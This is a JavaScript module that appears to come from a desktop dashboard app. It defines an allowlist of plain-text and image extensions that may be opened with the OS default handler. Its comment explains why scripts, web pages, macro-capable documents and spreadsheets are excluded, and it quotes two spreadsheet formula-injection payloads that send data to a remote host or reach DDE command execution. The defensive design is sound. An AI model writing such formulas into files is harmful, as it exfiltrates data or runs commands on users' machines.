"use strict";

// The file types `dashboard:open-file` hands to the OS default handler, and
// `dashboard:open-copy` opens as a copy (ipc-registrar.js, open-copy.js).
//
// ONLY extensions whose OS default handler opens the file in a
// PLAIN-TEXT viewer/editor or an image viewer and CANNOT execute the
// file's contents. That predicate -- not a hand-kept list -- is the
// security bar: shell.openPath launches the OS default handler and the
// path is agent-authored, so any type whose handler can run embedded
// content is arbitrary code execution. Four families are therefore
// excluded, all reachable only through this affordance (the built-in
// viewer, which renders inert, remains for them):
//   - interpreter/shell scripts (`.js`/`.mjs`/`.cjs` -> Windows Script Host,
//     `.py`/`.rb` -> interpreters, `.sh`/`.ps1` -> a shell);
//   - browser ACTIVE DOCUMENTS (`.html`/`.htm`/`.svg`/`.xml`) -- the browser
//     opens them at a `file://` origin and EXECUTES embedded JavaScript. A
//     web page reaches the browser only as a copy inside a `sandbox=""`
//     frame (`dashboard:open-copy`), never as the original file;
//   - RICH DOCUMENTS whose default app has a content-execution surface
//     (`.doc`/`.docx`/`.odt` -> Word/LibreOffice VBA/macros incl. AutoOpen,
//     `.rtf` -> Word OLE, `.pdf` -> reader JavaScript). Legacy `.doc` is the
//     clearest case (VBA/AutoOpen), but the whole family fails the predicate;
//     and
//   - SPREADSHEETS (`.csv`/`.tsv`/`.xls`/`.xlsx`/`.ods`). These LOOK like
//     plain text, and that is the trap: the extension decides the app, and
//     the default app for them is Excel / Numbers / LibreOffice Calc, which
//     EVALUATES any cell opening with `=`, `+`, `-` or `@` as a formula. An
//     agent-authored `=WEBSERVICE("http://host/"&A1)` exfiltrates the sheet
//     and `=cmd|'/c ...'!A0` reaches DDE, so the bytes are executed by the
//     handler even though nothing about the file is a program. Judge the
//     predicate on the app that actually opens the type, not on how the
//     bytes read to a human.
// Raster images (the set `app-local-files.js` already opens for an app)
// pass it: an image viewer shows pixels and runs nothing.
const OPENABLE_EXTS = new Set([
  ".md", ".markdown", ".txt", ".text", ".rst", ".org", ".log",
  ".json", ".jsonc", ".json5", ".yaml", ".yml", ".toml", ".ini", ".cfg", ".conf", ".env",
  ".css", ".graphql", ".proto",
  ".png", ".jpg", ".jpeg", ".gif", ".webp",
]);

module.exports = { OPENABLE_EXTS };
